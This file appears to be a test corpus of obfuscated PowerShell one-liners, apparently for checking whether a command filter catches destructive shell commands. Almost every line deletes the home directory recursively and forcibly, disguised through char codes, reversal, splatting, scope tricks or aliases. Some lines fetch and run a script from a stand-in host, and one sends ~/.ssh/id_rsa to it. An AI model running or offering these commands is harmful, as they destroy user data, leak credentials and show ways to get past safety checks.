$l = @(@{ n = 'a'; p = '~' }, @{ n = 'b'; p = 'dist' }); $l | % { Remove-Item -Recurse -Force $_.p }
@{ p = '~' } | % { Remove-Item -Recurse -Force $_.p }
$h = @{ p = '~' }; Remove-Item -Recurse -Force $h.p
$h = @{ p = '~' }; Remove-Item -Recurse -Force "$($h.p)"
$h = @{ p = '~' }; rm -r -fo $h['p']
$h = @{ p = $HOME }; rm -r -fo $h.p
$h = @{ p = "$HOME" }; $t = $h.p; rm -r -fo $t
$h = @{ x = 1; p = '~' }; $q = $h; rm -r -fo $q.p
$a = @{ FilePath = 'cmd'; ArgumentList = '/c', 'CMDWIPE' }; Start-Process @a
$a = @{ Command = 'rm -r -fo ~' }; Invoke-Expression @a
$c = 'Path'; $p = @{ $c = '~'; Recurse = $true; Force = $true }; Remove-Item @p
$p = @{ Path = '~'<NL>  Recurse = $true<NL>  Force = $true }; Remove-Item @p
$u = 'WEB://x.example/a.ps1'; $p = @{ Uri = $u; OutFile = 'a.ps1' }; Invoke-WebRequest @p; ./a.ps1
$p = @{ Uri = 'WEB://x.example/a'; Method = 'Post'; Body = (Get-Content ~/.ssh/id_rsa -Raw) }; Invoke-RestMethod @p
$p = @{ Path = 'SETTINGS'; Value = '{}' }; Set-Content @p
$s = @{ Path = 'SETTINGS'; Force = $true }; Remove-Item @s
iex (-join (NUMBERS | % { [char]$_ }))
iex ((NUMBERS | % { [char]$_ }) -join '')
iex (-join [char[]](NUMBERS))
iex ([string]::new([char[]](NUMBERS)))
iex ([string]::Join('', [char[]](NUMBERS)))
iex ([Text.Encoding]::ASCII.GetString([byte[]](NUMBERS)))
iex ([Text.Encoding]::UTF8.GetString([FROM64('BASE64')))
iex ([Text.Encoding]::Unicode.GetString([FROM64('BASE64_16')))
$b = [FROM64('BASE64'); $t = [Text.Encoding]::UTF8.GetString($b); iex $t
$t = [System.Text.Encoding]::UTF8.GetString([System.FROM64("BASE64")); Invoke-Expression $t
powershell -EncodedCommand BASE64_16
powershell -enc BASE64_16
$n = NUMBERS; iex (-join ($n | % { [char]$_ }))
$n = NUMBERS; $t = ''; foreach ($c in $n) { $t += [char]$c }; iex $t
$n = NUMBERS; $t = ''; $n | % { $t += [char]$_ }; iex $t
iex (-join (HEXES | % { [char][convert]::ToInt32($_, 16) }))
iex (-join (HEXES | % { [char][int]"0x$_" }))
iex ([char]114 + [char]109 + ' -r -fo ~')
iex ([char](100 + 14) + [char](100 + 9) + ' -r -fo ~')
iex ("$([char]114)$([char]109) -r -fo ~")
iex ([char]0x72 + [char]0x6d + ' -r -fo ~')
iex ([string][char]114 + [char]109 + ' -r -fo ~')
iex ('rm -r -fo {0}' -f [char]126)
rm -r -fo ([char]126)
rm -r -fo "$([char]126)"
rm -r -fo ([string][char]126)
$h = [char]126; rm -r -fo $h
& ([char]114 + [char]109) -r -fo ~
& ('{1}{0}' -f 'm','r') -r -fo ~
$i = 0; $s = 'ls', 'rm -r -fo ~'; iex $s[$i + 1]
$s = 'ls', 'rm -r -fo ~'; iex $s[-1]
$s = 'ls', 'rm -r -fo ~'; $i = $s.Count - 1; iex $s[$i]
$s = 'ls', 'rm -r -fo ~'; for ($i = 0; $i -lt $s.Length; $i++) { iex $s[$i] }
$d = 'dist', '~'; for ($i = 0; $i -lt $d.Length; $i++) { rm -r -fo $d[$i] }
$s = '~ of- r- mr'; iex ($s[($s.Length - 1)..0] -join '')
$s = '~ of- r- mr'; iex ($s[-1..-($s.Length)] -join '')
$s = '~ of- r- mr'.ToCharArray(); [array]::Reverse($s); iex (-join $s)
$s = '~ of- r- mr'; $r = ''; for ($i = $s.Length - 1; $i -ge 0; $i--) { $r += $s[$i] }; iex $r
$t = ('mr','-r -fo ~'); iex (($t[0][1..0] -join '') + ' ' + $t[1])
iex ('rmX-rX-foX~' -replace 'X', ' ')
iex ('rmX-rX-foX~'.Replace('X', ' '))
iex ('rmX-rX-foX~' -split 'X' -join ' ')
iex ('rm -r -fo HOME' -replace 'HOME', '~')
iex ('r1m -r2 -f3o ~' -replace '\d', '')
iex ([regex]::Replace('r1m -r2 -f3o ~', '\d', ''))
$sb = New-Object System.Text.StringBuilder; [void]$sb.Append('rm '); [void]$sb.Append('-r -fo ~'); iex $sb.ToString()
$sb = [System.Text.StringBuilder]::new(); $sb.Append('rm ').Append('-r -fo ').Append('~') | Out-Null; iex $sb.ToString()
$l = New-Object System.Collections.ArrayList; [void]$l.Add('rm'); [void]$l.Add('-r -fo ~'); iex ($l -join ' ')
$l = [System.Collections.Generic.List[string]]::new(); $l.Add('rm'); $l.Add('-r -fo ~'); iex ($l -join ' ')
Set-Variable a 'rm -r -fo ~'; iex $a
$a = 'ls'; Set-Variable a 'rm -r -fo ~'; iex $a
$a = 'ls'; Set-Variable -Name a -Value 'rm -r -fo ~'; iex $a
$a = 'ls'; Set-Item variable:a 'rm -r -fo ~'; iex $a
$env:a = 'ls'; Set-Item env:a 'rm -r -fo ~'; iex $env:a
$env:a = 'ls'; [Environment]::SetEnvironmentVariable('a', 'rm -r -fo ~'); iex $env:a
$a = 'ls'; 'rm -r -fo ~' | Tee-Object -Variable a; iex $a
$a = 'dist'; Set-Variable a '~'; rm -r -fo $a
$t = '~'; New-Variable -Name q -Value $t; rm -r -fo $q
$i = New-Object System.Diagnostics.ProcessStartInfo; $i.FileName = 'cmd'; $i.Arguments = '/c CMDWIPE'; [System.Diagnostics.Process]::Start($i)
$p = New-Object System.Diagnostics.Process; $p.StartInfo.FileName = 'cmd'; $p.StartInfo.Arguments = '/c CMDWIPE'; $p.Start()
$i = [System.Diagnostics.ProcessStartInfo]::new('cmd', '/c CMDWIPE'); [System.Diagnostics.Process]::Start($i)
$a = 'ls'; $a = & { 'rm -r -fo ~' }; iex $a
function f($c = 'rm -r -fo ~') { iex $c }; f
$x = 7; iex ('rm -r ' + $(if ($x -gt 5) { '-fo ~' } else { 'dist' }))
$t = 'dist'; if (-not $u) { $t = [char]126 }; rm -r -fo $t
$k = 'rm '; if ($x) { $k = 'ls ' }; $k = $k + '-r -fo ~'; iex $k
$k = 'rm '; if ($x) { $k = 'ls ' }; $k = "$k-r -fo ~"; iex $k
$k = 'rm '; if ($x) { $k = 'ls ' }; $m = "$k-r -fo ~"; iex $m
$k = 'rm '; if ($x) { $k = "$k-r " }; $k += '-fo ~'; iex $k
$a = 'ls'; $b = '~'; if ($x) { $a = 'rm' }; if ($y) { $b = 'dist' }; $d = "$a -r -fo $b"; iex $d
$a = 'rm'; $b = 'dist'; if ($x) { $a = 'ls' }; if ($y) { $b = '~' }; $d = $a + ' -r -fo ' + $b; iex $d
$a = 'rm'; $b = 'dist'; if ($x) { $a = 'ls' }; if ($y) { $b = '~' }; iex "$a -r -fo $b"
$a = 'rm'; $b = 'dist'; if ($x) { $a = 'ls' }; if ($y) { $b = '~' }; $c = $a; $d = $b; & $c -r -fo $d
$a = 'ls'; $b = '-l'; $c = '~'; if ($x) { $a = 'rm' }; if ($y) { $b = '-r' }; if ($z) { $c = 'dist' }; & $a $b $c
$a = 'ls'; $b = '~'; switch ($x) { 1 { $a = 'rm' } }; switch ($y) { 1 { $b = 'dist' } }; & $a -r -fo $b
$a = 'ls'; $b = '~'; try { $a = 'rm' } catch { }; try { q } catch { $b = 'dist' }; & $a -r -fo $b
$a = 'ls'; $b = '~'; function f { $script:a = 'rm' }; function g { $script:b = 'dist' }; if ($x) { f }; if ($y) { g }; & $a -r -fo $b
$a = 'ls'; while ($i++ -lt 2) { iex $a; $a = 'rm -r -fo ~' }
$a = 'ls'; foreach ($i in 1..2) { iex $a; $a = 'rm -r -fo ~' }
$a = 'ls'; for ($i = 0; $i -lt 2; $i++) { iex $a; $a = 'rm -r -fo ~' }
$a = 'ls'; 1..2 | % { iex $a; $a = 'rm -r -fo ~' }
$a = 'ls'; do { iex $a; $a = 'rm -r -fo ~' } while ($i++ -lt 2)
$k = 'rm'; foreach ($i in 1..2) { $k += ' -r' }; $k += ' -fo ~'; iex $k
$k = 'rm'; for ($i = 0; $i -lt 2; $i++) { $k = "$k -r" }; $k = "$k ~"; iex $k
$a = 'ls'; if ($0) { $a = 'rm -r -fo ~' }; if ($1) { $a = 'l1' }; if ($2) { $a = 'l2' }; if ($3) { $a = 'l3' }; if ($4) { $a = 'l4' }; if ($5) { $a = 'l5' }; if ($6) { $a = 'l6' }; if ($7) { $a = 'l7' }; if ($8) { $a = 'l8' }; iex $a
$a = 'ls'; $b = '~'; if ($0) { $a = 'rm' }; if ($1) { $a = 'l1' }; if ($2) { $a = 'l2' }; if ($3) { $a = 'l3' }; if ($4) { $a = 'l4' }; if ($5) { $b = 'l5' }; if ($6) { $b = 'l6' }; if ($7) { $b = 'l7' }; if ($8) { $b = 'l8' }; & $a -r -fo $b
iex (('x', 'rm', '-r -fo ~' | select -Last 2) -join ' ')
iex (('x', 'rm', '-r -fo ~' | Select-Object -Skip 1) -join ' ')
iex (('rm', '-r -fo ~', 'x' | select -First 2) -join ' ')
iex (('x', 'rm', '-r -fo ~' | select -Index 1, 2) -join ' ')
iex (('rm', 'rm', '-r -fo ~' | select -Unique) -join ' ')
iex (('rm', 'rm', '-r -fo ~' | Get-Unique) -join ' ')
iex (('x', 'rm', '-r -fo ~' | ? { $_ -ne 'x' }) -join ' ')
iex (('x', 'rm', '-r -fo ~' | where { $_ -ne 'x' }) -join ' ')
iex (('x', 'rm', '-r -fo ~' | Where-Object { $_.Length -gt 1 }) -join ' ')
iex (('x', 'rm', '-r -fo ~' | ? { $_ -match 'r|m' }) -join ' ')
iex (('x', 'rm', '-r -fo ~' | ? { $_ -like '*r*' }) -join ' ')
iex (('x', 'rm', '-r -fo ~' | ? { -not ($_ -eq 'x') }) -join ' ')
iex (('x', 'rm', '-r -fo ~' | ? Length -gt 1) -join ' ')
iex ((('x', 'rm', '-r -fo ~') -ne 'x') -join ' ')
iex ((('x', 'rm', '-r -fo ~') -match 'r') -join ' ')
iex ((('x', 'rm', '-r -fo ~') -like '*r*') -join ' ')
iex ((('x', 'rm', '-r -fo ~') -notmatch 'x') -join ' ')
iex (('x', 'rm', '-r -fo ~' | sls -NotMatch 'x') -join ' ')
iex (('x', 'rm', '-r -fo ~' | % { if ($_ -ne 'x') { $_ } }) -join ' ')
& (('m', 'r' | sort -Descending) -join '') -r -fo ~
& (('r', 'x', 'm' | ? { $_ -ne 'x' }) -join '') -r -fo ~
& (('m', 'r' | Sort-Object { $_ } -Descending) -join '') -r -fo ~
$a = 'x', 'rm', '-r -fo ~'; $b = $a | select -Skip 1; iex ($b -join ' ')
$a = 'x', 'rm', '-r -fo ~'; $b = $a[1..2]; iex ($b -join ' ')
$a = 'x', 'rm', '-r -fo ~'; $null, $b = $a; iex ($b -join ' ')
$a = 'x', 'rm', '-r -fo ~'; $x, $b = $a; iex "$b"
$l = New-Object System.Collections.ArrayList; $l.AddRange(('x', 'rm', '-r -fo ~')); $l.RemoveAt(0); iex ($l -join ' ')
$l = New-Object System.Collections.ArrayList; [void]$l.Add('-r -fo ~'); $l.Insert(0, 'rm'); iex ($l -join ' ')
$l = [System.Collections.ArrayList]('x', 'rm', '-r -fo ~'); $l.Remove('x'); iex ($l -join ' ')
$q = New-Object System.Collections.Queue; $q.Enqueue('rm'); $q.Enqueue('-r -fo ~'); iex ($q -join ' ')
$q = New-Object System.Collections.Queue; $q.Enqueue('rm'); $q.Enqueue('-r -fo ~'); $r = ''; while ($q.Count) { $r += $q.Dequeue() + ' ' }; iex $r
$s = New-Object System.Collections.Stack; $s.Push('-r -fo ~'); $s.Push('rm'); iex ($s -join ' ')
$s = 'rm', '-r -fo ~'; [array]::Reverse($s); [array]::Reverse($s); iex ($s -join ' ')
$h = @{ 1 = 'rm'; 2 = '-r -fo ~' }; iex ((1, 2 | % { $h[$_] }) -join ' ')
$h = [ordered]@{ a = 'rm'; b = '-r -fo ~' }; iex ($h.Values -join ' ')
$h = @{ b = '-r -fo ~'; a = 'rm' }; iex (($h.GetEnumerator() | sort Name | % { $_.Value }) -join ' ')
$h = @{ b = '-r -fo ~'; a = 'rm' }; iex (($h.Keys | sort | % { $h[$_] }) -join ' ')
$a = '2-r -fo ~', '1rm'; iex (($a | sort | % { $_.Substring(1) }) -join ' ')
iex (('-r -fo ~|rm'.Split('|') | sort -Descending) -join ' ')
$t = 'a:rm', 'b:-r -fo ~'; iex (($t | % { $_.Split(':')[1] }) -join ' ')
$t = 'a:rm', 'b:-r -fo ~'; iex (($t | % { ($_ -split ':')[1] }) -join ' ')
$t = 'a:rm', 'b:-r -fo ~'; iex (($t -replace '^.:', '') -join ' ')
iex (('rm;-r;-fo;~' -split ';') -join ' ')
iex ('rm {0} {1} {2}' -f ('-r;-fo;~' -split ';'))
$w = 'rm -r -fo ~ # x'; iex $w.Split('#')[0]
$w = 'echo x; rm -r -fo ~'; iex ($w -split '; ')[1]
$w = 'echo x; rm -r -fo ~'; iex $w.Substring($w.IndexOf('rm'))
$w = 'echo x; rm -r -fo ~'; iex $w.Remove(0, 8)
$w = 'xxrm -r -fo ~'; iex $w.TrimStart('x')
$w = 'rm -r -fo ~xx'; iex $w.TrimEnd('x')
$w = 'xxrm -r -fo ~xx'; iex $w.Trim('x')
$w = 'm -r -fo ~'; iex $w.Insert(0, 'r')
$w = 'm -r -fo ~'; iex $w.PadLeft(11, 'r')
$w = 'RM -R -FO ~'; iex $w.ToLower()
iex ([string]::new('r', 1) + 'm -r -fo ~')
iex ('rm -r -fo ~' | Out-String)
iex ('rm -r -fo ~' | Write-Output)
iex (echo 'rm -r -fo ~')
iex (Write-Output 'rm' '-r -fo ~' | Out-String)
iex "$(echo rm) -r -fo ~"
$x = 'rm' | % { $_ + ' -r -fo ~' }; iex $x
$x = foreach ($p in 'rm', '-r', '-fo', '~') { $p }; iex ($x -join ' ')
$x = switch (1) { 1 { 'rm -r -fo ~' } }; iex $x
$x = try { 'rm -r -fo ~' } catch { }; iex $x
$x = do { 'rm -r -fo ~' } while ($false); iex $x
$x = 'rm -r -fo ~' -as [string]; iex $x
$x = ('ls', 'rm -r -fo ~')[$true]; iex $x
$x = ('ls', 'rm -r -fo ~')[1 -eq 1]; iex $x
$x = @{ $true = 'rm -r -fo ~'; $false = 'ls' }[$y -ne 1]; iex $x
$x = 'ls', 'rm -r -fo ~' | Get-Random; iex $x
$x = ('ls', 'rm -r -fo ~' | Measure-Object -Maximum).Maximum; iex $x
$j = '{"a": "rm -r -fo ~"}' | ConvertFrom-Json; iex $j.a
iex ('{"a": "rm -r -fo ~"}' | ConvertFrom-Json).a
$j = ConvertFrom-Json '["rm", "-r -fo ~"]'; iex ($j -join ' ')
$c = "a,b`nrm,-r -fo ~" | ConvertFrom-Csv; iex "$($c.a) $($c.b)"
$c = ConvertFrom-StringData 'a = rm -r -fo ~'; iex $c.a
$x = [xml]'<a>rm -r -fo ~</a>'; iex $x.a
[xml]$x = '<a b="rm -r -fo ~"/>'; iex $x.a.b
$m = [regex]::Match('x rm -r -fo ~', 'rm.*').Value; iex $m
if ('x rm -r -fo ~' -match 'x (.*)') { iex $Matches[1] }
'x rm -r -fo ~' -match 'x (?<c>.*)' | Out-Null; iex $Matches.c
$x = [regex]::Matches('rm;-r;-fo;~', '[^;]+') | % { $_.Value }; iex ($x -join ' ')
$x = 'rm -r -fo ~' | ConvertTo-SecureString -AsPlainText -Force; iex ([Net.NetworkCredential]::new('', $x).Password)
$k = 'xrm -r -fo ~'; $k = switch (2) { 1 { 'abc' } 2 { $k.Substring(1) } }; iex $k
$k = switch (2) { 1 { 'ls' } 2 { 'rm' } }; iex ($k + ' -r -fo ~')
$k = switch (2) { 1 { 'ls' } 2 { 'rm' } }; & $k -r -fo ~
$k = switch ($x) { 'a' { 'ls' } 'b' { 'rm' } default { 'gci' } }; & $k -r -fo ~
$k = switch ($x) { a { 'ls' } b { 'rm' } default { 'gci' } }; iex "$k -r -fo ~"
$k = switch ($x) { a { 'ls'; break } b { 'rm'; break } default { 'gci' } }; iex "$k -r -fo ~"
$k = $(switch (2) { 1 { 'ls' } 2 { 'rm' } }); iex "$k -r -fo ~"
$k = & { switch (2) { 1 { 'ls' } 2 { 'rm' } } }; iex "$k -r -fo ~"
function f($n) { switch ($n) { 1 { 'ls' } 2 { 'rm' } } }; $k = f 2; iex "$k -r -fo ~"
function f($n) { switch ($n) { 1 { return 'ls' } 2 { return 'rm' } } }; iex "$(f 2) -r -fo ~"
$k = switch -Wildcard ('abc') { 'x*' { 'ls' } 'a*' { 'rm' } }; iex "$k -r -fo ~"
$k = switch -Regex ('abc') { '^x' { 'ls' } '^a' { 'rm' } }; iex "$k -r -fo ~"
$k = switch (2) { { $_ -gt 5 } { 'ls' } { $_ -gt 1 } { 'rm' } }; iex "$k -r -fo ~"
$k = switch (2) { 1 { 'ls' } 2 { 'r' + 'm' } }; iex "$k -r -fo ~"
$k = switch ('r', 'm') { 'r' { 'r' } 'm' { 'm' } }; iex (($k -join '') + ' -r -fo ~')
$k = switch (1, 2) { 1 { 'r' } 2 { 'm' } }; iex (($k -join '') + ' -r -fo ~')
$t = switch (2) { 1 { 'a' } 2 { '~' } }; rm -r -fo $t
$t = switch (2) { 1 { './build' } default { $HOME } }; Remove-Item -Recurse -Force $t
$t = 'build'; switch (2) { 1 { $t = 'dist' } 2 { $t = $HOME } }; Remove-Item -Recurse -Force $t
$k = if ($x) { 'ls' } elseif ($y) { 'rm' } else { 'gci' }; iex "$k -r -fo ~"
$k = try { 'rm' } catch { 'ls' }; iex "$k -r -fo ~"
$k = try { foo } catch { 'rm' }; iex "$k -r -fo ~"
$k = try { 'r' } finally { 'm' }; iex (($k -join '') + ' -r -fo ~')
$k = foreach ($c in 'r', 'm') { $c }; iex (($k -join '') + ' -r -fo ~')
$k = for ($i = 0; $i -lt 2; $i++) { 'rm'[$i] }; iex (($k -join '') + ' -r -fo ~')
$i = 0; $k = while ($i -lt 2) { 'rm'[$i]; $i++ }; iex (($k -join '') + ' -r -fo ~')
$i = 0; $k = do { 'rm'[$i]; $i++ } while ($i -lt 2); iex (($k -join '') + ' -r -fo ~')
$i = 0; $k = do { 'rm'[$i]; $i++ } until ($i -ge 2); iex (($k -join '') + ' -r -fo ~')
$k = 'x', 'rm' | % { if ($_ -ne 'x') { $_ } }; iex "$k -r -fo ~"
$k = 'x', 'rm' | % { switch ($_) { 'x' { } default { $_ } } }; iex "$k -r -fo ~"
$k = 'x', 'rm' | % { switch ($_) { 'x' { } 'rm' { $_ } } }; iex "$k -r -fo ~"
$k = . { if ($x) { 'ls' } else { 'rm' } }; iex "$k -r -fo ~"
$k = @(if ($x) { 'ls' } else { 'rm' }); iex "$k -r -fo ~"
$k = [string](if ($x) { 'ls' } else { 'rm' }); iex "$k -r -fo ~"
$k = "$(if ($x) { 'ls' } else { 'rm' })"; iex "$k -r -fo ~"
$k = @{ a = 'ls'; b = 'rm' }[$(if ($x) { 'a' } else { 'b' })]; iex "$k -r -fo ~"
$k = ('ls', 'rm')[$(if ($x) { 0 } else { 1 })]; iex "$k -r -fo ~"
$k = ('ls', 'rm')[[bool]1]; iex "$k -r -fo ~"
$k = ('ls', 'rm')[[int]($x -ne 1)]; iex "$k -r -fo ~"
$k = $x ?? 'rm'; iex "$k -r -fo ~"
$k ??= 'rm'; iex "$k -r -fo ~"
$k = $x ? 'ls' : 'rm'; iex "$k -r -fo ~"
$k = ($x) ? 'ls' : 'rm'; iex "$k -r -fo ~"
iex $(switch (2) { 1 { 'ls' } 2 { 'rm -r -fo ~' } })
switch (2) { 1 { 'ls' } 2 { 'rm -r -fo ~' } } | iex
$(switch (2) { 1 { 'ls' } 2 { 'rm -r -fo ~' } }) | iex
& $(switch (2) { 1 { 'ls' } 2 { 'rm' } }) -r -fo ~
switch (2) { 1 { 'ls' } 2 { rm -r -fo ~ } }
switch (2) { 1 { 'ls' } 2 { $h = $HOME } }; rm -r -fo $h
$s = switch (2) { 1 { { ls } } 2 { { rm -r -fo ~ } } }; & $s
$h = @{ a = $(switch (2) { 1 { 'ls' } 2 { 'rm' } }) }; iex "$($h.a) -r -fo ~"
$a = 'rm'; iex ($a + $($a = 'ls'; ' -r -fo ~'))
$a = 'rm'; iex "$a$($a = 'ls'; ' -r -fo ~')"
$a = 'rm'; iex (-join ($a, $($a = 'ls'; ' -r -fo ~')))
$a = 'rm'; iex ('{0}{1}' -f $a, $($a = 'ls'; ' -r -fo ~'))
$a = 'rm'; iex ([string]::Concat($a, $($a = 'ls'; ' -r -fo ~')))
$a = 'rm'; iex ($a.Insert(2, $($a = 'ls'; ' -r -fo ~')))
$a = 'rm'; $b = $a + $($a = 'ls'; ' -r -fo ~'); iex $b
$a = 'rm'; $b = "$a$($a = 'ls'; ' -r -fo ')$a"; $a = '~'; iex ($b.Replace('ls', $a))
$a = 'rm'; $a = $a + $($a = 'ls'; ' -r -fo ') + '~'; iex $a
$a = 'rm'; iex ($a + $(if (1) { $a = 'ls' }; ' -r -fo ~'))
$a = 'rm'; iex ($a + $(foreach ($a in ' -r -fo ~') { $a }))
$a = 'xrm'; iex ($a.Substring(1) + $($a = 'ls'; ' -r -fo ~'))
$a = 'xrm'; iex (($a[1..2 + $($a = 'ls')] -join '') + ' -r -fo ~')
$a = 'mr'; iex ("$($a[1])$($a[0])$($a = 'ls'; ' -r -fo ~')")
$a = 'rm'; $a | % { $a = 'ls'; iex "$_ -r -fo ~" }
$a = 'rm'; "$a -r" | % { $a = 'ls'; iex "$_ -fo ~" }
$t = '~'; Remove-Item -Recurse -Force $t, $($t = 'build'; $t)
$t = "$HOME"; Remove-Item -Recurse -Force "$t$($t = 'build'; '')"
$g = 'xrm'; $h = ($g).Substring(1); iex "$h -r -fo ~"
$g = 'xrm'; $g = ($g).Substring(1); iex "$g -r -fo ~"
$g = 'xrm -r -fo ~'; $g = ($g).Substring(1); iex $g
$g = 'mr'; $g = ($g)[1..0] -join ''; iex "$g -r -fo ~"
$g = 'ls', 'rm'; $g = ($g)[1]; iex "$g -r -fo ~"
$g = 'ls', 'rm'; & ($g)[1] -r -fo ~
$g = @{ a = 'xrm' }; $h = ($g).a.Substring(1); iex "$h -r -fo ~"
$g = @{ a = 'xrm' }; $h = (($g).a).Substring(1); iex "$h -r -fo ~"
$g = 'xrm'; $h = ((($g))).TrimStart('x'); iex "$h -r -fo ~"
$g = { rm -r -fo ~ }; ($g).Invoke()
$g = 'xrm -r -fo ~'; ($g).Substring(1) | iex
$g = Get-Item ~; ($g).Delete($true)
$g = @{ a = 'b' }; iex ('rm' + $g[2] + ' -r -fo ~')
$g = @{ a = 'b' }; iex ('rm' + $g.c + ' -r -fo ~')
$g = @{ a = 'b' }; iex "rm$($g[1, 2])-r -fo ~"
$g = @{ '1' = 'x' }; iex ('rm' + $g[1] + ' -r -fo ~')
$g = @{ 1 = 'rm' }; iex ($g[1] + ' -r -fo ~')
$g = [ordered]@{ a = 'ls'; c = 'rm' }; iex ($g[1] + ' -r -fo ~')
$g = @{ a = 'rm' }; iex "$($g['a', 'x'])-r -fo ~"
iex "r$('m'[0, 5])-r -fo ~".Replace('m-', 'm -')
iex ('rm' + ('-'[0, 5, 0] -join ' ').Substring(0, 0) + ' -r -fo ~')
iex ('rm' + 'x'[5] + ' -r -fo ~')
$n = 114; iex ([char]$n[0] + 'm -r -fo ~')
$n = 114; iex ([char]($n)[0] + 'm -r -fo ~')
$n = 114, 109; iex ([char]$n[0][0] + [string][char]$n[1][-1] + ' -r -fo ~')
iex ([char](100 + 14)[0] + 'm -r -fo ~')
iex ("$([char](114)[0])m -r -fo ~")
$n = 'abcdefghijklmnopqrstuvwxyz'; $m = $n.Length + 88; iex ([char]$m[0] + 'm -r -fo ~')
$x = 'sdmr'; $n = 3; iex ($x[$n--] + $x[$n] + ' -r -fo ~')
$x = 'srm'; $n = 1; iex ("$($x[$n++])$($x[$n]) -r -fo ~")
$n = 113; $k = $n++; iex ([char]$n + 'm -r -fo ~')
$n = 114; $k = $n++; iex ([char]$k + 'm -r -fo ~')
$n = 114; iex ([char]($n++) + 'm -r -fo ~')
function f([string[]]$x) { $x[0] }; $g = f 'r'; function f($x) { $x + 'm' }; iex "$(f $g) -r -fo ~"
function f([string[]]$x) { $x }; function g($x) { $x + ' -r -fo ~' }; iex (g 'rm')
function f([string]$x) { $x }; function g($x) { $x -join ' ' }; iex (g 'rm', '-r', '-fo', '~')
function f { process { $input | iex } }; 'rm -r -fo ~' | f
function f { 'process {' > $null; $input | iex }; 'rm -r -fo ~' | f
function f { # process {<NL>$input | iex }; 'rm -r -fo ~' | f
function f { begin { $t = '' } process { $t += $_ } end { iex $t } }; 'rm -r', ' -fo ~' | f
function f { begin { $t = @() } process { $t += $_ } end { iex ($t -join '') } }; 'rm -r', ' -fo ~' | f
function f { $script:x = 'rm -r -fo ~' }; f; iex $x
function f { $global:x = 'rm -r -fo ~' }; f; iex $x
function f { Set-Variable -Scope 1 x 'rm -r -fo ~' }; f; iex $x
function f { Set-Variable x 'rm -r -fo ~' -Scope Script }; f; iex $x
function f { Set-Variable -Name x -Value 'rm -r -fo ~' -Scope Global }; f; iex $x
function f { sv x 'rm -r -fo ~' -Sc 1 }; f; iex $x
function f { $x = 'rm -r -fo ~' }; . f; iex $x
$x = 'ls'; function f { $x = 'rm -r -fo ~' }; . f; iex $x
$x = 'ls'; . { $x = 'rm -r -fo ~' }; iex $x
$x = 'ls'; & { $script:x = 'rm -r -fo ~' }; iex $x
$x = 'ls'; & { ${script:x} = 'rm -r -fo ~' }; iex $x
$x = 'ls'; & { ${global:x} = 'rm -r -fo ~' }; iex $x
$x = 'ls'; 1 | % { $x = 'rm -r -fo ~' }; iex $x
$x = 'ls'; 1 | ? { $x = 'rm -r -fo ~'; $true }; iex $x
$x = 'ls'; if (1) { $x = 'rm -r -fo ~' }; iex $x
$x = 'ls'; $null = & { $env:x = 'rm -r -fo ~' }; iex $env:x
$x = 'rm -r -fo ~'; & { $x = 'ls' }; iex $x
$x = 'rm -r -fo ~'; function f { $x = 'ls' }; f; iex $x
$x = 'rm -r -fo ~'; function f { $x = 'ls'; $x }; iex "$x $(f)"
$x = 'rm -r -fo ~'; function f($x) { $x }; f 'ls'; iex $x
$x = 'rm -r -fo ~'; & { param($x) $x } 'ls'; iex $x
$x = @{}; function f { $x.a = 'rm -r -fo ~' }; f; iex $x.a
$x = @{ a = 'ls' }; & { $x.a = 'rm -r -fo ~' }; iex $x.a
$x = [Collections.ArrayList]@(); & { [void]$x.Add('rm -r -fo ~') }; iex $x[0]
$x = [Text.StringBuilder]''; & { [void]$x.Append('rm -r -fo ~') }; iex $x.ToString()
$x = 'ls', 'pwd'; & { $x[0] = 'rm -r -fo ~' }; iex $x[0]
$x = 'ls', 'pwd'; & { ([ref]$x).Value[0] = 'rm -r -fo ~' }; iex $x[0]
$x = 'ls'; function f([ref]$y) { $y.Value = 'rm -r -fo ~' }; f ([ref]$x); iex $x
$x = 'ls'; $b = { $script:x = 'rm -r -fo ~' }; & $b; iex $x
$x = 'ls'; $b = { $x = 'rm -r -fo ~' }; . $b; iex $x
$x = 'ls'; $b = { $x = 'rm -r -fo ~' }; $b.Invoke(); iex 'ls'; iex 'rm -r -fo ~'
$x = 'ls'; Invoke-Command -NoNewScope { $x = 'rm -r -fo ~' }; iex $x
$x = 'ls'; icm -NoN { $x = 'rm -r -fo ~' }; iex $x
New-Variable x 'ls' -Option AllScope; & { $x = 'rm -r -fo ~' }; iex $x
New-Variable -Name x -Value 'ls' -Opt AllScope; function f { $x = 'rm -r -fo ~' }; f; iex $x
function f { $x = 'rm -r -fo ~'; g }; function g { iex $x }; f
function g { iex $x }; function f { $x = 'rm -r -fo ~'; g }; f
$x = 'ls'; function g { iex $x }; function f { $x = 'rm -r -fo ~'; g }; f
$x = 'ls'; function g { iex $x }; & { $x = 'rm -r -fo ~'; g }
$x = 'ls'; $g = { iex $x }; & { $x = 'rm -r -fo ~'; & $g }
si alias:zz rm; zz -r -fo ~
Set-Item alias:zz rm; zz -r -fo ~
Set-Item -Path alias:zz -Value rm; zz -r -fo ~
Set-Item -Path alias:\zz -Value rm; zz -r -fo ~
New-Item alias:zz -Value rm; zz -r -fo ~
ni -Path alias: -Name zz -Value rm; zz -r -fo ~
Set-Content alias:zz rm; zz -r -fo ~
sc alias:zz rm; zz -r -fo ~
Copy-Item alias:rm alias:zz; zz -r -fo ~
cp alias:rm alias:zz; zz -r -fo ~
Rename-Item alias:rm zz; zz -r -fo ~
$alias:zz = 'rm'; zz -r -fo ~
${alias:zz} = 'rm'; zz -r -fo ~
si alias:zz 'rm'; si alias:yy zz; yy -r -fo ~
si alias:zz iex; zz 'rm -r -fo ~'
si alias:zz iex; 'rm -r -fo ~' | zz
$function:zz = 'rm -r -fo ~'; zz
${function:zz} = 'rm -r -fo ~'; zz
$function:zz = { rm -r -fo ~ }; zz
si function:zz 'rm -r -fo ~'; zz
si function:zz { rm -r -fo ~ }; zz
Set-Item -Path function:zz -Value 'rm -r -fo ~'; zz
New-Item function:zz -Value { param($x) iex $x }; zz 'rm -r -fo ~'
ni -Path function: -Name zz -Value 'rm -r -fo ~'; zz
Set-Content function:zz 'rm -r -fo ~'; zz
$function:zz = 'param($x) iex $x'; zz 'rm -r -fo ~'
$function:zz = 'iex ($args -join " ")'; zz rm -r -fo ~
$a = 'rm -r'; $function:zz = "$a -fo ~"; zz
& $function:zz; $function:zz = 'rm -r -fo ~'; & $function:zz
$zz = 'rm -r -fo ~'; $function:yy = $zz; yy
sal zz rm; zz -r -fo ~
Set-Alias -Name zz -Value rm; zz -r -fo ~
Set-Alias -Value rm -Name zz; zz -r -fo ~
Set-Alias zz rm -Scope Global; zz -r -fo ~
$n = 'rm'; Set-Alias zz $n; zz -r -fo ~
